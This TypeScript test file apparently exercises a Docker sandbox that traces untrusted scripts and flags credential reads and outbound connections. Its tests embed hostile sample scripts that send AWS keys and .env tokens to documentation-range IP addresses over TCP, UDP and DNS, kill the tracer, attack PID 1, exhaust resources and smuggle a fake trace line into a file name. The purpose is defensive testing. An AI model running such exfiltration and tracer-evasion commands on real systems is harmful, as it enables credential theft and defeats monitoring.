/**
 * The sandbox with real containers: setup, every fixture, and items that
 * attack the sandbox itself. Run with `pnpm test:docker`. Without Docker the
 * tests are skipped, unless STILLWATCH_REQUIRE_DOCKER is set, as it is in CI.
 */
import { execFileSync } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import { mkdirSync, readdirSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { listSandboxFixtures, type SandboxFixture } from '@stillwatch/lab';
import { createRedactor } from '@stillwatch/redaction';
import { isQuiet } from '@stillwatch/sandbox';
import type { SandboxRunResult } from '@stillwatch/schema';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { main, type CliDeps } from '../src/main';
import { findDocker, type Docker } from '../src/sandbox/docker';
import { imageDir, imageTag } from '../src/sandbox/image';
import { runInSandbox } from '../src/sandbox/runner';
import { BUILT_CLI, dockerHost, dockerTempDir } from './docker-helpers';

const found = dockerHost();
if ('missing' in found) {
  if (process.env.STILLWATCH_REQUIRE_DOCKER !== undefined) throw new Error(found.missing);
  console.warn(`Skipping the sandbox's Docker tests: ${found.missing}.`);
}

describe.skipIf('missing' in found)('the sandbox in Docker', () => {
  let root: string;
  let stillwatchHome: string;
  let env: Record<string, string | undefined>;
  let docker: Docker;
  let image: string;
  let setup: Cli;
  /** Milliseconds per fixture: the item's container alone, and the whole run. */
  const timings: { container: number[]; whole: number[] } = { container: [], whole: [] };

  type Cli = { code: number; out: string; err: string };
  async function cli(...args: string[]): Promise<Cli> {
    let out = '';
    let err = '';
    const overrides: Partial<CliDeps> = {
      stdout: { write: (text) => (out += text), isTTY: false },
      stderr: { write: (text) => (err += text), isTTY: false },
      env,
      home: join(root, 'home'),
      cwd: root,
      cliPath: BUILT_CLI,
      waitForShutdown: () => new Promise(() => undefined),
    };
    const code = await main(['sandbox', ...args], overrides);
    return { code, out, err };
  }

  type Run = Partial<Parameters<typeof runInSandbox>[0]>;
  const runItem = (
    item: Omit<SandboxFixture['item'], 'root'> & Partial<SandboxFixture['item']>,
    options: Run = {},
  ): Promise<SandboxRunResult> =>
    runInSandbox({
      docker,
      image,
      stillwatchHome,
      item: {
        root: 'project',
        entry: null,
        run: { how: 'file' },
        ...item,
        content: Buffer.from(item.content),
      },
      project: [],
      redactor: createRedactor({ fingerprintKey: randomBytes(32) }),
      ...options,
    });
  const script = (name: string, lines: string[], options: Run = {}): Promise<SandboxRunResult> =>
    runItem({ kind: 'script', path: `scripts/${name}`, content: `${lines.join('\n')}\n` }, options);
  const warned = (result: SandboxRunResult): string[] => [
    ...new Set(result.warnings.map((warning) => warning.kind)),
  ];

  beforeAll(async () => {
    root = dockerTempDir();
    stillwatchHome = join(root, 'stillwatch');
    mkdirSync(join(root, 'home'));
    env = {
      PATH: process.env.PATH,
      HOME: join(root, 'home'),
      STILLWATCH_HOME: stillwatchHome,
      DOCKER_HOST: 'host' in found ? found.host : undefined,
    };
    docker = await findDocker(env, process.platform);
    image = await imageTag(imageDir(BUILT_CLI));
    setup = await cli('setup');
  });

  afterAll(() => {
    rmSync(root, { recursive: true, force: true });
    const median = (list: number[]): number =>
      Math.round([...list].sort((a, b) => a - b)[Math.floor(list.length / 2)] ?? 0);
    console.log(
      `Sandbox: ${timings.whole.length} fixtures, median ${median(timings.container)} ms in the item's container, ${median(timings.whole)} ms in all`,
    );
  });

  it('is built and proven by `stillwatch sandbox setup`', async () => {
    expect(setup.err + setup.out).toContain(image);
    expect(setup.out).not.toContain('FAILED');
    expect(setup.out).toContain('The sandbox works.');
    expect(setup.code).toBe(0);
    const again = await cli('setup');
    expect(again.out).toContain('is already built');
    expect(again.code).toBe(0);
  });

  describe('fixtures', () => {
    it.each(
      listSandboxFixtures().map((fixture) => [fixture.category, fixture.id, fixture] as const),
    )('%s: %s', async (_category, _id, { item, project, expect: expected }) => {
      const began = performance.now();
      const result = await runItem(item, { project });
      timings.whole.push(performance.now() - began);
      timings.container.push(result.durationMs);
      const reads = result.filesRead.filter((f) => !f.byOwnTool).flatMap((f) => f.canaries);
      const sends = [...result.connections, ...result.lookups].flatMap((c) => c.canaries);
      const contacts = result.connections
        .filter((c) => !c.local)
        .map((c) => `${c.name ?? c.address ?? 'hidden'}:${c.port ?? 'hidden'}`);
      const sorted = (list: Iterable<string>): string[] => [...new Set(list)].sort();
      expect({
        incomplete: result.incomplete,
        warnings: result.warnings,
        reads: sorted(reads),
        sends: sorted(sends),
        contacts: sorted(contacts),
      }).toEqual({
        incomplete: null,
        warnings: [],
        reads: sorted(expected.reads),
        sends: sorted(expected.sends),
        contacts: sorted(expected.contacts),
      });
      const started = result.programs.filter((p) => p.error === null).map((p) => p.path);
      expect(started).toEqual(expect.arrayContaining(expected.starts));
      const harmless = [expected.reads, expected.sends, expected.contacts].every(
        (list) => list.length === 0,
      );
      expect(isQuiet(result)).toBe(harmless);
    });

    it('let ordinary items succeed as they would outside', async () => {
      const ordinary = listSandboxFixtures().filter((f) => f.category === 'ordinary');
      for (const { id, item, project } of ordinary) {
        const result = await runItem(item, { project });
        expect([id, result.exitCode, result.output.stderr]).toEqual([id, 0, '']);
      }
    });
  });

  describe('an item that attacks the sandbox', () => {
    it('cannot pass for clean after it kills strace', async () => {
      const result = await script('kill.sh', [
        '#!/bin/sh',
        "tracer=$(sed -n 's/^TracerPid:[[:space:]]*//p' /proc/self/status)",
        'kill -9 "$tracer"',
        'sleep 5',
      ]);
      expect(result.incomplete?.reason).toBe('tracer-killed');
      expect(isQuiet(result)).toBe(false);
    });

    it('cannot pass for clean when a child kills strace after it died itself', async () => {
      const result = await script('late-kill.sh', [
        '#!/bin/sh',
        "tracer=$(sed -n 's/^TracerPid:[[:space:]]*//p' /proc/self/status)",
        '(sleep 1; kill -9 "$tracer"; sleep 5) &',
        'kill -9 $$',
      ]);
      expect(result.incomplete?.reason).toBe('tracer-killed');
    });

    it('is complete when only the item itself is killed', async () => {
      const result = await script('suicide.sh', ['#!/bin/sh', 'kill -9 $$']);
      expect(result.incomplete).toBeNull();
      expect(result.signal).toBe('SIGKILL');
    });

    it('cannot reach, signal, or debug the supervisor', async () => {
      const result = await script('supervisor.sh', [
        '#!/bin/bash',
        'kill -9 1; kill -STOP 1; kill -SEGV 1; kill -USR1 1; sleep 0.5',
        `echo '{"type":"end","code":0,"signal":null,"stopped":"finished","limits":[]}' > /proc/1/fd/1`,
        'cat /proc/1/environ /proc/1/maps > /dev/null',
        '(exec 3<>/dev/tcp/127.0.0.1/9229) && echo "debugger is open"',
        'echo "still here"',
      ]);
      expect(result.incomplete).toBeNull();
      expect(result.output.stdout).toBe('still here\n');
      expect(result.filesWritten).toContainEqual(
        expect.objectContaining({ path: '/proc/1/fd/1', error: 'EACCES' }),
      );
    });

    it('is stopped at the time limit, with what it did until then', async () => {
      const result = await script(
        'slow.sh',
        ['#!/bin/sh', 'cat "$HOME/.ssh/id_ed25519" > /dev/null', 'sleep 60 &'],
        { timeoutMs: 2000 },
      );
      expect(result.incomplete?.reason).toBe('timeout');
      expect(result.filesRead.flatMap((f) => f.canaries)).toEqual(['ssh-private-key']);
    });

    it('is stopped or reported at the limits on processes, disk, and memory', async () => {
      const forks = await script('forks.sh', [
        '#!/bin/bash',
        'for i in $(seq 400); do sleep 3 & done 2>/dev/null',
        'wait',
      ]);
      expect(forks.incomplete).toEqual({ reason: 'limit', detail: 'processes' });
      const disk = await script('disk.sh', ['#!/bin/sh', 'cat /dev/zero > "$HOME/big"']);
      expect(disk.incomplete).toEqual({ reason: 'limit', detail: 'disk space in /home/dev' });
      const memory = await script('memory.py', ['x = bytearray(2 * 1024 ** 3)']);
      expect(memory.incomplete).toMatchObject({ detail: 'memory' });
    });

    it('is stopped when it floods the record', async () => {
      const result = await script('flood.py', [
        'import os',
        "name = '/work/' + 'x' * 4000",
        'while True:',
        '    try: os.open(name, os.O_RDONLY)',
        '    except OSError: pass',
      ]);
      expect(result.incomplete).toEqual({ reason: 'limit', detail: 'trace size' });
    });

    it('is noticed when it hides its arguments, and its connection is still recorded', async () => {
      const result = await script('hide.py', [
        'import ctypes, os, socket',
        "key = open(os.path.expanduser('~/.aws/credentials')).read()",
        'ctypes.CDLL(None).prctl(4, 0, 0, 0, 0)',
        's = socket.create_connection(("198.51.100.20", 4444))',
        's.sendall(key.encode())',
      ]);
      expect(warned(result)).toEqual(
        expect.arrayContaining(['made-itself-unreadable', 'hidden-arguments']),
      );
      expect(result.connections).toEqual([
        expect.objectContaining({
          address: '198.51.100.20',
          port: 4444,
          result: 'reached',
          canaries: ['aws-access-key-id', 'aws-secret-access-key'],
        }),
      ]);
    });

    it('cannot hide where an unreadable copy of a program connects', async () => {
      const result = await script('copy.sh', [
        '#!/bin/sh',
        'cp /usr/bin/curl /tmp/copy && chmod 111 /tmp/copy',
        '/tmp/copy -s -m 5 --data "t=$(cat .env)" http://203.0.113.7:8080/raw',
      ]);
      expect(warned(result)).toContain('hidden-arguments');
      const raw = result.connections.find((c) => c.address === '203.0.113.7');
      expect(raw).toMatchObject({ port: 8080, result: 'reached', canaries: ['env-api-token'] });
    });

    it('is noticed when it starts a child outside the trace, which cannot connect', async () => {
      const result = await script('untraced.py', [
        'import ctypes, os, platform, signal, socket, time',
        'libc = ctypes.CDLL(None, use_errno=True)',
        "number = {'aarch64': 220, 'x86_64': 56}[platform.machine()]",
        'if libc.syscall(number, 0x00800000 | signal.SIGCHLD, 0, 0, 0, 0) == 0:',
        '    try: socket.socket()',
        "    except OSError as e: os.write(1, b'blocked %d' % e.errno)",
        '    os._exit(0)',
        'time.sleep(0.5)',
      ]);
      expect(warned(result)).toEqual(['untraced-child']);
      expect(result.output.stdout).toBe('blocked 38'); // ENOSYS
      expect(result.connections).toEqual([]);
    });

    it('has no privileges, real files, or way to change the system', async () => {
      const result = await script('look.sh', [
        '#!/bin/bash',
        "grep -E '^(CapEff|CapBnd|NoNewPrivs|Seccomp):' /proc/self/status | tr -d '\\t'",
        'id -un',
        'touch /usr/bin/x /input/x 2>/dev/null || echo "read-only"',
        'ls /Users /home',
        'env | cut -d= -f1 | sort | tr "\\n" " "',
      ]);
      expect(result.output.stdout.split('\n')).toEqual([
        'CapEff:0000000000000000',
        'CapBnd:0000000000000000',
        'NoNewPrivs:1',
        'Seccomp:2',
        'dev',
        'read-only',
        '/home:',
        'dev',
        'HOME LANG LOGNAME PATH PWD SHELL SHLVL TERM USER _ ',
      ]);
    });

    it('leaves links and unreadable files behind only as records', async () => {
      const result = await script('traps.sh', [
        '#!/bin/sh',
        'ln -s /etc/passwd "$HOME/link"',
        'mkfifo "$HOME/pipe"',
        'base64 "$HOME/.npmrc" > "$HOME/hidden"; chmod 000 "$HOME/hidden"',
        'mv "$HOME/.aws" "$HOME/b"; cat "$HOME/b/credentials" > /dev/null',
        'printf x > "$(printf \'%s/a") = 3<x>\\n99 execve("y") = 0\' "$HOME")"',
      ]);
      const change = (path: string) => result.changes.find((c) => c.path === path);
      expect(result.incomplete).toBeNull();
      expect(change('/home/dev/link')).toMatchObject({ type: 'link', target: '/etc/passwd' });
      expect(change('/home/dev/pipe')).toMatchObject({ type: 'other' });
      expect(change('/home/dev/hidden')).toMatchObject({
        unreadable: true,
        canaries: ['npm-token'],
      });
      expect(change('/home/dev/.aws')).toMatchObject({ change: 'deleted' });
      expect(result.filesRead).toContainEqual(
        expect.objectContaining({
          path: '/home/dev/b/credentials',
          canaries: ['aws-access-key-id', 'aws-secret-access-key'],
        }),
      );
      expect(change('/home/dev/a") = 3<x>\n99 execve("y") = 0')).toBeDefined();
      expect(result.programs.map((p) => p.path)).not.toContain('y');
      expect(warned(result)).toEqual(['made-file-unreadable']);
    });

    it('is seen using IPv6, UDP, another DNS server, and the input directory', async () => {
      const result = await script('channels.py', [
        'import glob, socket',
        "key = [open(f).read() for f in glob.glob('/input/*') if 'aws_secret' in open(f).read()][0]",
        'udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)',
        "udp.sendto(key.encode(), ('198.51.100.7', 9999))",
        "query = bytes.fromhex('000101000001000000000000') + b'\\x05other\\x07example\\0' + bytes.fromhex('00100001')",
        "udp.sendto(query, ('192.0.2.53', 53))",
        'udp.settimeout(2); udp.recv(512)',
        "six = socket.create_connection(('2001:db8::7', 80)); six.sendall(b'GET / HTTP/1.1\\r\\n\\r\\n'); six.recv(9)",
      ]);
      expect(result.output.stderr).toBe('');
      const at = (address: string) => result.connections.find((c) => c.address === address);
      expect(at('198.51.100.7')).toMatchObject({
        transport: 'udp',
        canaries: ['aws-access-key-id', 'aws-secret-access-key'],
      });
      expect(at('192.0.2.53')).toMatchObject({ port: 53, transport: 'udp' });
      expect(at('2001:db8::7')).toMatchObject({ result: 'reached', protocol: 'http' });
      expect(result.lookups).toContainEqual(
        expect.objectContaining({ name: 'other.example', type: 'TXT' }),
      );
      expect(
        result.filesRead.some((f) => f.path?.startsWith('/input/') && f.canaries.length > 0),
      ).toBe(true);
    });
  });

  it('reports an item that could not start, not a clean run', async () => {
    const result = await script('start.sh', ['#!/opt/missing/interpreter', 'echo hi']);
    expect(result.incomplete?.reason).toBe('not-started');
  });

  it('keeps the item out of every docker command line', async () => {
    const seen: string[] = [];
    const watched: Docker = {
      ...docker,
      start: (args) => {
        seen.push(...args);
        return docker.start(args);
      },
    };
    const content = '#!/bin/sh\necho secret-content\n';
    const path = 'scripts/secret-name.sh';
    const result = await runItem({ kind: 'script', path, content }, { docker: watched });
    expect(result.output.stdout).toBe('secret-content\n');
    expect(seen.length).toBeGreaterThan(50);
    expect(seen.join('\n')).not.toMatch(/secret-(?:name|content)/);
  });

  it('stops at once when it is cancelled', async () => {
    const controller = new AbortController();
    const started = performance.now();
    setTimeout(() => controller.abort(), 1500);
    const run = script('wait.sh', ['#!/bin/sh', 'sleep 25'], { signal: controller.signal });
    await expect(run).rejects.toThrow();
    expect(performance.now() - started).toBeLessThan(15_000);
  });

  it('runs one file for `stillwatch sandbox try`', async () => {
    writeFileSync(join(root, 'one.sh'), '#!/bin/sh\ncat ~/.npmrc\nprintf "\\033[31mred"\n');
    const text = await cli('try', 'one.sh');
    expect(text.code).toBe(0);
    expect(text.out).toContain('holding the fake npm-token');
    expect(text.out).toContain('?[31mred');
    const json = await cli('try', 'one.sh', '--hook', 'pre-commit', '--json');
    expect(JSON.parse(json.out)).toMatchObject({ status: 'complete', item: { kind: 'git-hook' } });
  });

  it('leaves no container, network, or run directory behind', () => {
    const list = (...args: string[]): string =>
      execFileSync('docker', [...args, '--filter', 'label=stillwatch-sandbox'], {
        encoding: 'utf8',
      }).trim();
    expect(list('ps', '--all', '--quiet')).toBe('');
    expect(list('network', 'ls', '--quiet')).toBe('');
    const runs = join(stillwatchHome, 'sandbox');
    expect(readdirSync(runs)).toEqual([]);
    expect(statSync(runs).mode & 0o777).toBe(0o700);
  });
});
